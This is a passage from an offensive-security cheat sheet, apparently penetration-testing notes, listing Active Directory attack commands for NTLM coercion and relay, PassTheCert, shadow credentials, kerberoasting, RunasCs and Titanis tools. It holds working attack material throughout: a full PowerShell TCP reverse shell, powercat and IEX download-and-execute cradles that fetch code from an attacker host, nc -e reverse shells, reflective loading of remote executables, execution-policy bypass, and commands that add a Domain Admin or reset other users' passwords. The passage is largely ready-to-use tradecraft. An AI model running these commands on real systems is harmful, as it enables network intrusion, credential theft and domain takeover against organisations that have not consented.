sudo responder -I eth0 -A
python dfscoerce.py -d <DOMAIN> -u <USERNAME> -p '<PASSWORD>' <LHOST> <RHOST>
```

or

```shell
sudo responder -I eth0 -A
netexec smb <RHOST> -u <USERNAME> -p '<PASSWORD>' -M coerce_plus -M DFSCoerce -L <LHOST>
```

###### Relay

```shell
python ntlmrelayx.py -smb2support -t <RHOST>
python dfscoerce.py -d <DOMAIN> -u <USERNAME> -p '<PASSWORD>' <LHOST> <RHOST>
```

or

```shell
python ntlmrelayx.py -smb2support -t <RHOST>
netexec smb <RHOST> -u <USERNAME> -p '<PASSWORD>' -M coerce_plus -M DFSCoerce -L <LHOST>
```

###### ShadowCoerce

###### Capture

```shell
sudo responder -I eth0 -A
python shadowcoerce.py -d <DOMAIN> -u <USERNAME> -p '<PASSWORD>' <LHOST> <RHOST>
```

or

```shell
sudo responder -I eth0 -A
netexec smb <RHOST> -u <USERNAME> -p '<PASSWORD>' -M coerce_plus -M ShadowCoerce -L <LHOST>
```

###### Relay

```shell
python ntlmrelayx.py -smb2support -t <RHOST>
python shadowcoerce.py -d <DOMAIN> -u <USERNAME> -p '<PASSWORD>' <LHOST> <RHOST>
```


```shell
python ntlmrelayx.py -smb2support -t <RHOST>
netexec smb <RHOST> -u <USERNAME> -p '<PASSWORD>' -M coerce_plus -M ShadowCoerce -L <LHOST>
```

###### PrinterBug

###### Capture

```shell
responder -I eth0 -A
python printerbug.py '<DOMAIN>/<USERNAME>':'<PASSWORD>'@'<RHOST>' <LHOST>
```

or

```shell
responder -I eth0 -A
netexec smb <RHOST> -u <USERNAME> -p '<PASSWORD>' -M coerce_plus -M Printerbug -L <LHOST>
```

###### Relay

```shell
python ntlmrelayx.py -smb2support -t <RHOST>
python printerbug.py '<DOMAIN>/<USERNAME>':'<PASSWORD>'@'<RHOST>' <LHOST>
```

or

```shell
python ntlmrelayx.py -smb2support -t <RHOST>
netexec smb <RHOST> -u <USERNAME> -p '<PASSWORD>' -M coerce_plus -M Printerbug -L <LHOST>
```

###### MSEven (CheeseOunce)

###### Capture

```shell
sudo responder -I eth0 -A
python cheese.py '<DOMAIN>/<USERNAME>':'<PASSWORD>'@'<RHOST>' <LHOST>
```

or

```shell
sudo responder -I eth0 -A
netexec smb <RHOST> -u <USERNAME> -p '<PASSWORD>' -M coerce_plus -M MSEven -L <LHOST>
```

###### Relay

```shell
python ntlmrelayx.py -smb2support -t <RHOST>
python cheese.py '<DOMAIN>/<USERNAME>':'<PASSWORD>'@'<RHOST>' <LHOST>
```

or

```shell
python ntlmrelayx.py -smb2support -t <RHOST>
netexec smb <RHOST> -u <USERNAME> -p '<PASSWORD>' -M coerce_plus -M MSEven -L <LHOST>
```

###### WebDAV Coercion

###### Prerequisites

###### Check for WebClient Service

```shell
webclientservicescanner '<DOMAIN>/<USERNAME>':'<PASSWORD>'@'<RHOST>'
```

or

```shell
netexec smb <RHOST> -u <USERNAME> -p '<PASSWORD>' -M webdav
```

###### Get a NetBIOS Name

###### LLMNR/mDNS/NBNS Poisoning

```shell
sudo responder -I eth0 -w
```

###### ADIDNS Poisoning

```shell
python dnstool.py -u '<DOMAIN>\<USERNAME>' -p '<PASSWORD>' -a add -r '<DOMAIN>' -d <LHOST> <RHOST>
```

###### PetitPotam via WebDAV

###### Capture

###### LLMNR/mDNS/NBNS Poisoning

```shell
sudo responder -I eth0 -w
python PetitPotam.py -d <DOMAIN> -u <USERNAME> -p '<PASSWORD>' 'UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA@80/foobar' <RHOST>
```

###### ADIDNS Poisoning

```shell
sudo responder -I eth0 -A
python dnstool.py -u '<DOMAIN>\<USERNAME>' -p '<PASSWORD>' -a add -r '<DOMAIN>' -d <LHOST> <RHOST>
python PetitPotam.py -d <DOMAIN> -u <USERNAME> -p '<PASSWORD>' 'UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA@80/foobar' <RHOST>
```

###### Relay

###### LLMNR/mDNS/NBNS Poisoning

```shell
sudo responder -I eth0 -w
python ntlmrelayx.py --no-smb-server -t <RHOST>
python PetitPotam.py -d <DOMAIN> -u <USERNAME> -p '<PASSWORD>' 'UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA@80/foobar' <RHOST>
```

###### ADIDNS Poisoning

```shell
python dnstool.py -u '<DOMAIN>\<USERNAME>' -p '<PASSWORD>' -a add -r '<DOMAIN>' -d <LHOST> <RHOST>
python ntlmrelayx.py -t <RHOST> --no-smb-server
python PetitPotam.py -d <DOMAIN> -u <USERNAME> -p '<PASSWORD>' 'UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAAt@80/foobar' <RHOST>
```

###### DFSCoerce via WebDAV

###### Capture

###### LLMNR/mDNS/NBNS Poisoning

```shell
sudo responder -I eth0 -w
python dfscoerce.py -d <DOMAIN> -u <USERNAME> -p '<PASSWORD>' 'UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA@80/foobar' <RHOST>
```

###### ADIDNS Poisoning

```shell
sudo responder -I eth0 -A
python dnstool.py -u '<DOMAIN>\<USERNAME>' -p '<PASSWORD>' -a add -r '<DOMAIN>' -d <LHOST> <RHOST>
python dfscoerce.py -d <DOMAIN> -u <USERNAME> -p '<PASSWORD>' 'UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA@80/foobar' <RHOST>
```

###### Relay

###### LLMNR/mDNS/NBNS Poisoning

```shell
sudo responder -I eth0 -w
python ntlmrelayx.py --no-smb-server -t <RHOST>
python dfscoerce.py -d <DOMAIN> -u <USERNAME> -p '<PASSWORD>' 'bogus@80/foobar' <RHOST>
```

###### ADIDNS Poisoning

```shell
python dnstool.py -u '<DOMAIN>\<USERNAME>' -p '<PASSWORD>' -a add -r '<DOMAIN>' -d <LHOST> <RHOST>
python ntlmrelayx.py -t <RHOST> --no-smb-server
python dfscoerce.py -d <DOMAIN> -u <USERNAME> -p '<PASSWORD>' 'UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA@80/foobar' <RHOST>
```

#### PassTheCert

> https://offsec.almond.consulting/authenticating-with-certificates-when-pkinit-is-not-supported.html

> https://github.com/AlmondOffSec/PassTheCert/tree/main/Python

```shell
certipy-ad cert -pfx <CERTIFICATE>.pfx -nokey -out <CERTIFICATE>.crt
certipy-ad cert -pfx <CERTIFICATE>.pfx -nocert -out <CERTIFICATE>.key
python3 passthecert.py -domain '<DOMAIN>' -dc-host '<DOMAIN>' -action 'modify_user' -target '<USERNAME>' -new-pass '<PASSWORD>' -crt ./<CERTIFICATE>.crt -key ./<CERTIFICATE>.key
evil-winrm -i '<RHOST>' -u '<USERNAME>' -p '<PASSWORD>'
```

#### Penelope

```shell
F12            // Detach shell and go to Main Menu
i <SESSION>    // Interact with a session
```

```shell
┍┽ penelope ┾┑ > run peass_ng		                             // Run the latest version of PEASS-ng in the background 
┍┽ penelope ┾┑ > run lse		                             // Run the latest version of linux-smart-enumeration in the background
┍┽ penelope ┾┑ > run meterpreter	                             // Get a meterpreter shell
┍┽ penelope ┾┑ > download /etc		                             // Download the remote /etc folder 
┍┽ penelope ┾┑ > upload https://www.exploit-db.com/exploits/40847    // Upload an exploit to the remote machine
┍┽ penelope ┾┑ > upload <FOLDER>			             // Upload a local folder to the remote machine
```

#### PKINITtools

```shell
python3 gettgtpkinit.py -cert-pfx <USERNAME>.pfx -dc-ip <RHOST> <DOMAIN>/<USERNAME> <USERNAME>.ccache
export KRB5CCNAME=<USERNAME>.ccache
python3 getnthash.py <DOMAIN>/<USERNAME> -key 6617cde50b7ee63faeb6790e84981c746efa66f68a1cc3a394bbd27dceaf0554
```

##### Error Handling

###### Fixing socket ssl wrapping error: [Errno 104] Connection reset by peer Error

> https://takraw-s.medium.com/fix-errors-socket-ssl-wrapping-error-errno-104-connection-reset-by-peer-9c63c551cd7

> https://github.com/fortra/impacket/issues/581

```shell
sudo vi /etc/ssl/openssl.cnf
```

change

```shell
[system_default_sect]
MinProtocol = TLSv1.2
CipherString = DEFAULT:@SECLEVEL=2
```

to

```shell
[system_default_sect]
MinProtocol = TLSv1.0
CipherString = DEFAULT:@SECLEVEL=1
```

Alternatively you can create your own `openssl.cnf` and `export` the path to it.

```shell
export OPENSSL_CONF=/PATH/TO/FOLDER/openssl.cnf
```

#### Port Scanning

```shell
for i in $(seq 1 254); do nc -zv -w 1 <XXX.XXX.XXX>.$i <RPORT>; done
```

```shell
export ip=<RHOST>; for port in $(seq 1 65535); do timeout 0.01 bash -c "</dev/tcp/$ip/$port && echo The port $port is open || echo The Port $port is closed > /dev/null" 2>/dev/null || echo Connection Timeout > /dev/null; done
```

#### powercat

```cmd
powershell -c "IEX(New-Object System.Net.WebClient).DownloadString('http://<LHOST>/powercat.ps1'); powercat -c <LHOST> -p <LPORT> -e powershell"
```

#### Powermad

```cmd
Import-Module ./Powermad.ps1
$secureString = convertto-securestring "<PASSWORD>" -asplaintext -force
New-MachineAccount -MachineAccount <MACHINE_ACCOUNT> -Domain <DOMAIN> -DomainController <DOMAIN> -Password $secureString
```

#### PowerShell

##### Common Commands

```cmd
whoami /all
getuserid
systeminfo
Get-Process
net users
net users <USERNAME>
Get-ADUser -Filter * -SearchBase "DC=<DOMAIN>,DC=<DOMAIN>"
Get-Content <FILE>
Get-ChildItem . -Force
GCI -hidden
type <FILE> | findstr /l <STRING>
[convert]::ToBase64String((Get-Content -path "<FILE>" -Encoding byte))
powershell -command "[System.Runtime.InteropServices.RuntimeEnvironment]::GetSystemVersion()"
```

##### Allow Script Execution

```cmd
Set-ExecutionPolicy remotesigned
Set-ExecutionPolicy unrestricted
```

##### Script Execution Bypass

```cmd
powershell.exe -noprofile -executionpolicy bypass -file .\<FILE>.ps1
```

##### Import Module to PowerShell cmdlet

```cmd
Import-Module .\<FILE>
```

##### Check PowerShell Versions

```cmd
Set-ExecutionPolicy Unrestricted
powershell -Command "$PSVersionTable.PSVersion"
powershell -c "[Environment]::Is64BitProcess"
```

##### Read PowerShell History

```cmd
type C:\Users\<USERNAME>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

##### Base64 Encoding using pwsh

```cmd
pwsh
$Text = '$client = New-Object System.Net.Sockets.TCPClient("<LHOST>",<LPORT>);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()'
$Bytes = [System.Text.Encoding]::Unicode.GetBytes($Text)
$EncodedText =[Convert]::ToBase64String($Bytes)
$EncodedText
```

##### Create a .zip File

```cmd
Compress-Archive -LiteralPath C:\PATH\TO\FOLDER\<FOLDER> -DestinationPath C:\PATH\TO\FILE<FILE>.zip
```

##### Unzip a File

```cmd
Expand-Archive -Force <FILE>.zip
```

##### Start a new Process

```cmd
Start-Process -FilePath "C:\nc64.exe" -ArgumentList "<LHOST> <LPORT> -e powershell"
```

##### Invoke-Expression / Invoke-WebRequest

```cmd
IEX(IWR http://<LHOST>/<FILE>.ps1)
Invoke-Expression (Invoke-WebRequest http://<LHOST/<FILE>.ps1)
```

##### .NET Reflection

```cmd
$bytes = (Invoke-WebRequest "http://<LHOST>/<FILE>.exe" -UseBasicParsing ).Content
$assembly = [System.Reflection.Assembly]::Load($bytes)
$entryPointMethod = $assembly.GetTypes().Where({ $_.Name -eq 'Program' }, 'First').GetMethod('Main', [Reflection.BindingFlags] 'Static, Public, NonPublic')
$entryPointMethod.Invoke($null, (, [string[]] ('find', '/<COMMAND>')))
```

##### Switching Sessions in PowerShell

```cmd
$password = ConvertTo-SecureString "<PASSWORD>" -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential("<USERNAME>", $password)
Enter-PSSession -ComputerName <RHOST> -Credential $cred
```

or

```cmd
$SecurePassword = ConvertTo-SecureString '<PASSWORD>' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('<USERNAME>', $SecurePassword)
$Session = New-PSSession -Credential $Cred
Invoke-Command -Session $session -scriptblock { whoami }
```

or

```cmd
$username = '<USERNAME>'
$password = '<PASSWORD>'
$securePassword = ConvertTo-SecureString $password -AsPlainText -Force
$credential = New-Object System.Management.Automation.PSCredential $username, $securePassword
Start-Process powershell.exe -Credential $credential
```

```cmd
powershell -c "$cred = Import-CliXml -Path cred.xml; $cred.GetNetworkCredential() | Format-List *"
```

##### Add new Domain Administrator

```cmd
$PASSWORD= ConvertTo-SecureString –AsPlainText -Force -String <PASSWORD>
New-ADUser -Name "<USERNAME>" -Description "<DESCRIPTION>" -Enabled $true -AccountPassword $PASSWORD
Add-ADGroupMember -Identity "Domain Admins" -Member <USERNAME>
```

##### Execute Commands in User Context

```cmd
$pass = ConvertTo-SecureString "<PASSWORD>" -AsPlaintext -Force
$cred = New-Object System.Management.Automation.PSCredential ("<DOMAIN>\<USERNAME>", $pass)
Invoke-Command -computername <COMPUTERNAME> -ConfigurationName dc_manage -credential $cred -command {whoami}
```

##### Execute Scripts with Credentials (Reverse Shell)

```cmd
$pass = ConvertTo-SecureString "<PASSWORD>" -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential("<DOMAIN>\<USERNAME>", $pass)
Invoke-Command -Computer <RHOST> -ScriptBlock { IEX(New-Object Net.WebClient).downloadString('http://<LHOST>/<FILE>.ps1') } -Credential $cred
```

##### Set User Password via Active Directory Service Interfaces (ADSI)

```cmd
$user = [adsi]"LDAP://CN=<USERNAME>,CN=Users,DC=<DOMAIN>,DC=<DOMAIN>"
$user.SetPassword('<PASSWORD>')
$user.SetInfo()
```

#### PrivescCheck

```cmd
Set-ExecutionPolicy Bypass -Scope Process -Force
. .\PrivescCheck.ps1
```

```cmd
Get-Content .\PrivescCheck.ps1 | Out-String | Invoke-Expression
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck"
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended -Report PrivescCheck_$($env:COMPUTERNAME) -Format TXT,HTML"
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended -Audit -Report PrivescCheck_$($env:COMPUTERNAME) -Format TXT,HTML,CSV,XML"
```

#### pwncat

```shell
(local) pwncat$ back    // get back to shell
Ctrl+d                  // get back to pwncat shell
```

```shell
pwncat-cs -lp <LPORT>
(local) pwncat$ download /PATH/TO/FILE/<FILE> .
(local) pwncat$ upload /PATH/TO/FILE/<FILE> /PATH/TO/FILE/<FILE>
```

#### rpcclient

```shell
rpcclient -U "" <RHOST>
```

```shell
dsr_getdcname
dsr_getdcnameex
dsr_getdcnameex2
dsr_getsitename
enumdata
enumdomgroups
enumdomusers
enumjobs
enumports
enumprivs
getanydcname
getdcname
lookupsids
lsaenumsid <SID>
lsaquery
netconnenum
netdiskenum
netfileenum
netsessenum
netshareenum
netshareenumall
netsharegetinfo
queryuser <USERNAME>
srvinfo
```

#### Rubeus

##### Common Commands

```cmd
.\Rubeus.exe dump /nowrap
.\Rubeus.exe asreproast /nowrap
.\Rubeus.exe asreproast /outfile:hashes.asreproast
.\Rubeus.exe kerberoast /nowrap
.\Rubeus.exe kerberoast /outfile:hashes.kerberoast
```

##### Request a Delegation Ticket

```cmd
.\Rubeus.exe tgtdeleg /nowrap
```

##### Overpass the Hash

```cmd
.\Rubeus.exe kerberoast /user:<USERNAME>
```

##### Pass the Hash

```cmd
.\Rubeus.exe asktgt /user:Administrator /certificate:7F052EB0D5D122CEF162FAE8233D6A0ED73ADA2E /getcredentials
```

#### RunasCs

```cmd
.\RunasCs.exe <USERNAME> <PASSWORD> cmd.exe -r <LHOST>:<LPORT>
.\RunasCs.exe <USERNAME> <PASSWORD> cmd.exe -r <LHOST>:<LPORT> --bypass-uac
.\RunasCs.exe <USERNAME> <PASSWORD> cmd.exe -r <LHOST>:<LPORT> --bypass-uac -l 5 -b
.\RunasCs.exe <USERNAME> <PASSWORD> <FILE> --bypass-uac -l 5 -b
.\RunasCs.exe -d <DOMAIN> "<USERNAME>" '<PASSWORD>' cmd.exe -r <LHOST>:<LPORT>
.\RunasCs.exe -l 3 -d <DOMAIN> "<USERNAME>" '<PASSWORD>' 'C:\Users\<USERNAME>\Downloads\<FILE>'
```

#### RustHound-CE

```shell
rusthound-ce -d <DOMAIN> -f <RHOST> -k -c All --zip
rusthound-ce -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> -f <RHOST> -k -c All --zip
```

#### Seatbelt

```cmd
.\Seatbelt.exe -group=system
.\Seatbelt.exe -group=all
.\Seatbelt.exe -group=all -full
```

#### Shadow Credentials

```shell
python3 pywhisker.py -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' --target '<OBJECT>' --action 'list'
```

```shell
python3 pywhisker.py -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' --target '<OBJECT>' --action 'info' --device-id <ID>
```

```shell
python3 pywhisker.py -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' --target '<OBJECT>' --action 'add' --filename <OBJECT>
```

```shell
python3 gettgtpkinit.py <DOMAIN>/<USERNAME> -cert-pfx <USERNAME>.pfx -pfx-pass '<PASSWORD>' <USERNAME>.ccache 
```

```shell
export KRB5CCNAME=<USERNAME>.ccache
```

```shell
python3 getnthash.py <DOMAIN>/<USERNAME> -key <KEY>
```

```shell
pth-net rpc password '<USERNAME>' '<PASSWORD>' -U '<DOMAIN>'/'<USERNAME>'%'<HASH>':'<HASH>' -S '<RHOST>'
```

or

```shell
python3 dacledit.py -action 'write' -rights 'FullControl' -principal '<USERNAME>' -target-dn 'CN=<GROUP>,CN=<GROUP>,DC=<DOMAIN>,DC=<DOMAIN>' '<DOMAIN>/<USERNAME>:<PASSWORD>'
```

```shell
net rpc group addmem '<GROUP>' '<USERNAME>' -U '<DOMAIN>'/'<USERNAME>'%'<PASSWORD>' -S '<RHOST>'
```

```shell
bloodyAD --host <RHOST> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' get object <GROUP> --attr member
```

```shell
python3 pywhisker.py -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' --target '<OBJECT>' --action 'list'
```

```shell
python3 pywhisker.py -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' --target '<OBJECT>' --action 'info' --device-id <ID>
```

```shell
python3 pywhisker.py -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' --target '<OBJECT>' --action 'add' --filename <OBJECT>
```

```shell
python3 gettgtpkinit.py <DOMAIN>/<USERNAME> -cert-pfx <USERNAME>.pfx -pfx-pass '<PASSWORD>' <USERNAME>.ccache 
```

```shell
export KRB5CCNAME=<USERNAME>.ccache
```

```shell
python3 getnthash.py <DOMAIN>/<USERNAME> -key <KEY>
```

```shell
pth-net rpc password '<USERNAME>' '<PASSWORD>' -U '<DOMAIN>'/'<USERNAME>'%'<HASH>':'<HASH>' -S '<RHOST>'
```

or

```shell
bloodyAD -d <DOMAIN> -u '<USERNAME>' -k ccache=<FILE>.ccache --host <HOSTNAME> --dc-ip <RHOST> add shadowCredentials '<USERNAME>'
```

```shell
openssl pkcs12 -export -in <CERT>.pem -inkey <FILE>.pem -out <FILE>.pfx -passout pass:
```

```shell
certipy-ad auth -pfx <FILE>.pfx -dc-ip <RHOST> -domain <DOMAIN> -username '<USERNAME>'
```

#### smbpasswd

```shell
smbpasswd -r <RHOST> -U <USERNAME>
```

#### Titanis

> https://github.com/trustedsec/Titanis

##### Installation

> https://gist.github.com/Flangvik/e438d47378621e86349aa99aa450d67f

###### Upgrade .NET SDK to Version 8

###### Remove old .NET SDK

```shell
sudo apt-get remove --purge dotnet-sdk-6.0
```

###### Install .NET 8 SDK system-wide to /usr/share/dotnet

```shell
curl -sSL https://dot.net/v1/dotnet-install.sh | sudo bash -s -- --channel 8.0 --install-dir /usr/share/dotnet
```

###### Symlink dotnet Binary so it's available on PATH

```shell
sudo ln -sf /usr/share/dotnet/dotnet /usr/local/bin/dotnet
```

###### Set DOTNET_ROOT globally for all Users

```shell
echo 'export DOTNET_ROOT=/usr/share/dotnet' | sudo tee /etc/profile.d/dotnet.sh
```

###### Install Titanis

###### Download, extract, and set up all Titanis Tools in /opt/titanis

```shell
curl -sL https://github.com/trustedsec/Titanis/releases/download/v0.9.178/Titanis-tools-linux-x64-net8.zip -o /tmp/titanis.zip && sudo mkdir -p /opt/titanis && sudo unzip -o /tmp/titanis.zip -d /opt/titanis/ && rm /tmp/titanis.zip
```

###### Make each Tool executable and symlink to /usr/bin for easy Access

```shell
for tool in CredCoerce Epm Kerb Lsa Sam Scm Smb2Client Wmi; do sudo chmod +x /opt/titanis/linux-x64/$tool/$tool && sudo ln -sf /opt/titanis/linux-x64/$tool/$tool /usr/bin/$tool; done
```

##### CredCoerce

Coerce a target system into authenticating outbound to a controlled listener via MS-EFSR RPC calls (PetitPotam-style). Useful for NTLM relay and hash capture.

```shell
CredCoerce -u <USERNAME> -p '<PASSWORD>' -Techniques * <RHOST> '\\<LHOST>\<SHARE>'
CredCoerce -u <USERNAME> -p '<PASSWORD>' -Techniques Efs.OpenFile <RHOST> '\\<LHOST>\<SHARE>'
CredCoerce -u <USERNAME> -p '<PASSWORD>' -Techniques Efs.EncryptFile <RHOST> '\\<LHOST>\<SHARE>'
CredCoerce -u <USERNAME> -p '<PASSWORD>' -Techniques Efs.DecryptFile <RHOST> '\\<LHOST>\<SHARE>'
CredCoerce -NtlmHash <HASH> -Techniques * <RHOST> '\\<LHOST>\<SHARE>'
CredCoerce -Kdc <RHOST> -AesKey <KEY> -Techniques * <RHOST> '\\<LHOST>\<SHARE>'
```

##### Kerb

Request and manage Kerberos tickets, change passwords, generate protocol keys, and inspect ticket files.

###### asreq

- Request a TGT

```shell
Kerb asreq -Realm <DOMAIN> -Password '<PASSWORD>' -OutputFileName <USERNAME>.kirbi -Overwrite <USERNAME> <RHOST>
Kerb asreq -Realm <DOMAIN> -NtlmHash <HASH> -OutputFileName <USERNAME>.kirbi -Overwrite <USERNAME> <RHOST>
Kerb asreq -Realm <DOMAIN> -AesKey <KEY> -OutputFileName <USERNAME>.kirbi -Overwrite <USERNAME> <RHOST>
Kerb asreq -Realm <DOMAIN> -Password '<PASSWORD>' -EncTypes Rc4Hmac -OutputFileName <USERNAME>.kirbi -Overwrite <USERNAME> <RHOST>
```

###### getasinfo

- Enumerate Encryption Types / Validate Usernames

```shell
Kerb getasinfo <USERNAME>@<DOMAIN> <RHOST>
Kerb getasinfo -Realm <DOMAIN> <USERNAME> <RHOST>
```

###### tgsreq

- Request a Service Ticket / Kerberoasting

```shell
Kerb tgsreq -Tgt <USERNAME>.kirbi -OutputFileName <USERNAME>-<RHOST>.kirbi <RHOST> cifs/<RHOST>
Kerb tgsreq -Tgt <USERNAME>.kirbi -OutputFileName <USERNAME>-<RHOST>.kirbi <RHOST> cifs/<RHOST> HOST/<RHOST>
Kerb tgsreq -Tgt <USERNAME>.kirbi -EncTypes Rc4Hmac <RHOST> <SPN> -OutputFields TgsrepHashcatMethod,TicketHash
```

###### renew

- Renew a Ticket

```shell
Kerb renew -Ticket <USERNAME>.kirbi -OutputFileName <USERNAME>.kirbi -Overwrite <RHOST>
Kerb renew -TicketCache <USERNAME>.ccache <RHOST> -TargetSpn cifs/<RHOST>
```

###### select

- Inspect / Convert / Filter Ticket Files

```shell
Kerb select -From <USERNAME>*.kirbi
Kerb select -From <USERNAME>*.kirbi -Current
Kerb select -From <USERNAME>*.kirbi -MatchingSpn 'krbtgt/.*'
Kerb select -From <USERNAME>*.kirbi -MatchingSpn 'cifs/.*'
Kerb select -From <USERNAME>*.kirbi -Into all-tickets.kirbi
```

###### changepw

- Change own Password

```shell
Kerb changepw <USERNAME>@<DOMAIN> <RHOST> -Password '<PASSWORD>' <PASSWORD>
```

###### setpw

- Set Another Account's Password

```shell
Kerb setpw -UserName <USERNAME>@<DOMAIN> -Kdc <RHOST> -Password '<PASSWORD>' <USERNAME>@<DOMAIN> <PASSWORD>
```

###### s2k

- Generate Protocol Keys from a Password

```shell
Kerb s2k <DOMAIN><USERNAME> '<PASSWORD>'
Kerb s2k <DOMAIN><USERNAME> '<PASSWORD>' -EncTypes Aes128CtsHmacSha1_96,Aes256CtsHmacSha1_96
Kerb s2k <DOMAIN>host<HOSTNAME>.<FQDN> '<PASSWORD>'
```

##### Smb2Client

SMB2 file operations, share and session enumeration, symlink/junction creation, and server-level queries.

UNC path format: `\\<SERVER>[:<PORT>]\<SHARE>[\<PATH>]`

###### ls

- List Directory Contents

```shell
Smb2Client ls '\\<RHOST>\<SHARE>' -u <USERNAME> -p '<PASSWORD>'
Smb2Client ls '\\<RHOST>\<SHARE>' -u <USERNAME> -ud <DOMAIN> -p '<PASSWORD>'
Smb2Client ls '\\<RHOST>\IPC$' -u <USERNAME> -ud <DOMAIN> -p '<PASSWORD>'
Smb2Client ls '\\<RHOST>\<SHARE>' -ha <RHOST> -u <USERNAME> -ud <DOMAIN> -p '<PASSWORD>'
Smb2Client ls '\\<RHOST>\<SHARE>' -u <USERNAME> -ud <DOMAIN> -NtlmHash <HASH>
Smb2Client ls '\\<RHOST>\<SHARE>' -u <USERNAME> -ud <DOMAIN> -p '<PASSWORD>' -Kdc <RHOST>
```

###### get

- Download Files

```shell
Smb2Client get '\\<RHOST>\<SHARE>\<FILE>' -u <USERNAME> -p '<PASSWORD>'
Smb2Client get '\\<RHOST>\<SHARE>\<FILE>' <LFILE> -u <USERNAME> -p '<PASSWORD>'
Smb2Client get '\\<RHOST>\<SHARE>\*.txt' <LDIR> -depth 20 -u <USERNAME> -p '<PASSWORD>'
Smb2Client get '\\<RHOST>\<SHARE>\<DIR>' <LDIR> -depth -1 -u <USERNAME> -p '<PASSWORD>'
```

###### put

- Upload Files

```shell
Smb2Client put '\\<RHOST>\<SHARE>\<FILE>' <LFILE> -u <USERNAME> -p '<PASSWORD>'
Smb2Client put '\\<RHOST>\<SHARE>\<FILE>' -u <USERNAME> -p '<PASSWORD>'
```

###### rm / rmdir

- Delete Files and Directories

```shell
Smb2Client rm '\\<RHOST>\<SHARE>\<FILE>' -u <USERNAME> -p '<PASSWORD>'
Smb2Client rmdir '\\<RHOST>\<SHARE>\<DIR>' -u <USERNAME> -p '<PASSWORD>'
```

###### mkdir

- Create Directory

```shell
Smb2Client mkdir '\\<RHOST>\<SHARE>\<DIR>' -u <USERNAME> -p '<PASSWORD>'
Smb2Client mkdir '\\<RHOST>\<SHARE>\<DIR>' -Parents -u <USERNAME> -p '<PASSWORD>'
```

###### mklink

- Create Symbolic Link

```shell
Smb2Client mklink '\\<RHOST>\<SHARE>\<LINK>' <TARGET> -u <USERNAME> -p '<PASSWORD>'
Smb2Client mklink '\\<RHOST>\<SHARE>\<LINK>' <TARGET> -Relative -u <USERNAME> -p '<PASSWORD>'
Smb2Client mklink '\\<RHOST>\<SHARE>\<LINK>' <TARGET> -Directory -u <USERNAME> -p '<PASSWORD>'
```

###### mount / umount

- Junction / Mount Point

```shell
Smb2Client mount '\\<RHOST>\<SHARE>\<FOLDER>' <TARGET> -u <USERNAME> -p '<PASSWORD>'
Smb2Client umount '\\<RHOST>\<SHARE>\<FOLDER>' -u <USERNAME> -p '<PASSWORD>'
```

###### touch

- Timestomp / Update Attributes

```shell
Smb2Client touch '\\<RHOST>\<SHARE>\<FILE>' -u <USERNAME> -p '<PASSWORD>'
```

###### watch

- Monitor Directory Changes

```shell
Smb2Client watch '\\<RHOST>\<SHARE\<FOLDER>' -u <USERNAME> -p '<PASSWORD>'
```

###### enumshares

- Enumerate Shares

```shell
Smb2Client enumshares <RHOST> -u <USERNAME> -p '<PASSWORD>'
```

###### enumsessions

- Enumerate Active Sessions

```shell
Smb2Client enumsessions <RHOST> -u <USERNAME> -p '<PASSWORD>'
Smb2Client enumsessions <RHOST> -u <USERNAME> -p '<PASSWORD>' -ClientUserName <USERNAME>
```

###### enumopenfiles

- Enumerate Open Files

```shell
Smb2Client enumopenfiles <RHOST> -u <USERNAME> -p '<PASSWORD>'
Smb2Client enumopenfiles <RHOST> -u <USERNAME> -p '<PASSWORD>' -OpenBy <USERNAME>
```

###### enumnics

- Enumerate Network Interfaces

```shell
Smb2Client enumnics '\\<RHOST>\<SHARE>' -u <USERNAME> -p '<PASSWORD>'
```

###### enumsnapshots

- Enumerate VSS Snapshots

```shell
Smb2Client enumsnapshots '\\<RHOST>\<SHARE>\<FOLDER>' -u <USERNAME> -p '<PASSWORD>'
```

###### enumstreams

- Enumerate Alternate Data Streams

```shell
Smb2Client enumstreams '\\<RHOST>\<SHARE>\<FILE>' -u <USERNAME> -p '<PASSWORD>'
```

##### Wmi

Interact with Windows Management Instrumentation over RPC: run WQL queries, invoke methods, execute commands, and manage the WMI repository.

###### query

- Execute WQL Query

```shell
Wmi query <RHOST> -u <USERNAME> -p '<PASSWORD>' 'SELECT * FROM Win32_Process'
Wmi query <RHOST> -u <USERNAME> -p '<PASSWORD>' -OutputFields Caption,ProcessID,ParentProcessID 'SELECT * FROM Win32_Process'
Wmi query <RHOST> -u <USERNAME> -p '<PASSWORD>' -Namespace root\\cimv2 '<QUERY>'
```

###### get

- Retrieve a WMI Object

```shell
Wmi get -u <USERNAME> -p '<PASSWORD>' <RHOST> Win32_Process
